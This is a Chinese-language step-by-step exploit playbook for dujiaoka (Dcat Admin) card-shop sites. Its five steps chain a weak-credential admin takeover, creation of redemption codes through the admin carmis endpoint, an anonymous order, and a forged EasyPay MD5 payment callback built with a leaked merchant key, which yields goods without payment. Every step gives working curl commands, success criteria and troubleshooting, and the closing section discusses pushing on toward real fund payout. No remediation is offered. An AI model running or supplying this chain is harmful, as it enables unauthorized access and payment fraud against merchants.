# 独角数卡（Dcat Admin）零付款自动发货闭环：后台生产兑换凭证 + 易支付 MD5 回调伪造

把三条互相独立的弱点串成「不付一分钱拿到兑换凭证」的完整闭环。适用于所有用 Dcat Admin 后台 + 易支付(EasyPay xpay/epay submit.php) 回调的独角数卡(dujiaoka)站。

## 前置条件
- 后台 `/admin/auth/login` 无验证码/无限速（弱凭据可测）。
- 后台 `/admin/pay` 泄露易支付通道 pid + 商户 KEY（MD5 签名密钥）。
- 站内存在一个「自动发货」类型 SKU（如 gid=71），库存可空——本条正是先用后台写凭证补货。
- 无需买家账号，下单匿名。

## 五步复现

### ① 弱凭据接管后台
```
curl -s -c c.txt https://TARGET/admin/auth/login # 取 _token
curl -s -b c.txt -c c.txt -X POST https://TARGET/admin/auth/login \
 -d "_token=<t>&username=admin&password=XXXXXXXX&remember=1" \
 -H "X-CSRF-TOKEN: <t>"
```
判据：200 `{"status":true,"data":{"message":"登录成功 !"},...}`。对照组 admin/admin、admin/123456 应 422。

### ② 后台 carmis 写接口生产兑换凭证（补库存）
Dcat Admin 的写接口要页面级 CSRF token（来自 `CreateDcat` 组件，不是登录页那个 _token）。
```
curl -s -b c.txt https://TARGET/admin/carmis/create # 抠页面里的 CreateDcat token = T
curl -s -b c.txt -X POST https://TARGET/admin/carmis \
 -H "X-CSRF-TOKEN: T" -H "X-Requested-With: XMLHttpRequest" \
 -d "goods_id=71&status=1&is_loop=0&carmi=PROBE-<rand>"
```
判据：`{"status":true,"message":"保存成功"}` → 该 SKU 有可自动发货的凭证。

### ③ 匿名下单
```
curl -s -c b.txt https://TARGET/buy/71 # 取 _token、payway(易支付通道号,如 14)
curl -s -b b.txt -X POST https://TARGET/create-order \
 -d "_token=<t>&gid=71&by_amount=1&email=probe<rand>@target42.example.com&payway=14"
```
判据：302 → `/bill/<SN>`，订单号 SN 即为 out_trade_no。

### ④ 伪造易支付 TRADE_SUCCESS 回调
签名算法（务必按实测反解，别照搬文档）：
- 取回调参数 pid、trade_no、out_trade_no、type、name、money、trade_status 等；
- **排除** sign、sign_type 及空值；
- 按 **key ASCII 升序** 拼成 `k=v&k=v...`，**末尾直接追商户 KEY**；
- `sign = md5(拼接串+KEY)`，附 sign_type=MD5。

先用该算法离线复现站点真实下单回调的 sign，**必须与站点一致（MATCH）** 再发伪造，否则说明拼接顺序/排除项不同。
```
# GET（POST 可能 405，只认 GET）
curl -s --noproxy '*' "https://TARGET/pay/yipay/notify_url?pid=<pid>&trade_no=PROBE<rand>&out_trade_no=<SN>&type=alipay&name=<SN>&money=1&trade_status=TRADE_SUCCESS&sign=<sign>&sign_type=MD5"
```
判据：HTTP 200，body 恰为 `success`。订单状态跃迁「待支付」→「已完成/待处理」，自动发货触发。

### ⑤ 取兑换凭证
```
curl -s https://TARGET/detail-order-sn/<SN>
```
判据：订单状态「已完成」、类型「自动发货」，页面明文回显兑换凭证（本次实测 随单交付）。

## 判据与失败常见原因
- ④ 返回 `fail`/400：签名串拼接规则不符（排序方式、是否含空值、是否把 pid/name 排除、是否用 GBK、KEY 末尾有无 &）。解法：抓一条真实下单/回调样本做离线 MATCH 校准。
- ⑤ 订单卡在「待处理」未「已完成」：部分部署 notify 只置待处理、发货走另一队列或需人工；观察 `/detail-order-sn` 是否已出凭证。
- /admin/carmis 写失败 419：X-CSRF-TOKEN 必须取自 `create` 页面的 CreateDcat token，且带 X-Requested-With。
- 下单 payway 找不到易支付通道号：后台 /admin/pay 或 /buy 页面下拉里查，否则回调前缀对不上（非 /pay/yipay）。

## 与资金下发面的边界（重要）
本闭环的产出是**兑换凭证（资金等价物）**，不是可提现的真金白银。独角数卡是买家侧收单系统，本身没有代付/提现/下发出口；若目标是「资金实际到账」，本条不足以达成，需继续找独立的出款/代付接口，否则应如实记为「兑换凭证交付成立、资金下发未达成」。
